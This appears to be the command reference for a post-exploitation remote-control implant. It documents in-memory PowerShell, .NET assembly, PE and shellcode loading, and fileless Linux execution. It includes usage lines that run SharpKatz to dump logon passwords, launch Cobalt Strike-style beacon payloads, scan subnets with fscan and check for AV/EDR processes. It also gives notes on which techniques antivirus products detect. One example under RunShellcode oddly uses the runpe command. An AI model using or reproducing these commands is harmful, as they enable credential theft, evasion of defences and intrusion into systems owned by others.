## Command list

| Commands         |               Usage                |                   Description                   |
| :--------------- | :--------------------------------: | :---------------------------------------------: |
| nps              |      nps “powershell command”      |       Unmanaged run powershell in memory        |
| Inline-assembly  | inline-assembly “FilePath” “args”  |          Inline execute .net assembly           |
| execute-assembly | execute-assembly “FilePath” “args” | Fork child process execute loader .net assembly |
| runpe            |      runpe “FilePath” “args”       |    loader C/C++ PE in the memory for Windwos    |
| RunShellcode     |   RunShellcode “BinPath” “args”    |         Loader shellcode file in memory         |
| shell            |        shell “cmd command”         |                 Execute command                 |
| powershell       |  powershell “powershell command”   |  Execute powershell command for Win/Linux/Mac   |
| checkAV          |              checkAV               |             Detect AV/EDR processes             |
| upload           |   upload “RemotePath” “FilePath”   |            Upload File to the target            |
| memfd            |      memfd “FilePath” “args”       |        PE loader in the memory for Linux        |
| help             |                help                |                View command list                |
| cls              |                cls                 |                  Clear screen                   |

## Notes

### 1.nps

Execute unmanaged powershell, which is the abbreviation of nopowershell, and execute powershell commands in memory.

There are two ways to load nps, depending on the Fork parameter in profile.json

When Fork = true, cross-process execution (load nps using execute-assembly)

When Fork = false, inline execution (load using inline-assembly)

```powershell
nps ipconfig /all
```

### 2.Inline-assembly

Load .net assemblies without processes, avoiding the characteristics of creating processes

For example, the SharpKatz.exe loading example

```
Inline-assembly C:\Windows\SharpKatz.exe --Command logonpasswords
```

### 3.execute-assembly

The traditional way of loading .net assemblies across processes is similar to Fork&&Run (note that this is a traditional injection technique, which will be detected by 360 Core Crystal and Kaspersky)

For example, the SharpKatz.exe loading example

```
execute-assembly C:\Windows\SharpKatz.exe --Command logonpasswords
```

### 4.Runpe

The traditional way of loading native PE across processes, including programs written in C/C++/Go/Rust

For example, the fscan loading example (an additional -h is required when loading)

```
runpe C:\Windows\fscan64.exe -h -h 192.168.1.1/24
```

Or load other PE files to launch third-party C2/RAT

```
runpe C:\Windows\beacon.exe
```

### 5.shell

Shell executes ordinary commands on Windows, Linux, and MacOS, but it is easy to be detected by AV/EDR as a process chain. Compared with nps, shell is a relatively unsafe penetration operation command

```
shell whoami
```

### 6.Runshellcode

For example, load a third-party Bin file

```
runpe C:\Windows\beacon.bin
```

### 7.memfd

Fork&&Run mode in Linux, implement fileless memory execution of elf file

```
memfd root\home\fscan -h 192.168.1.1/24
```
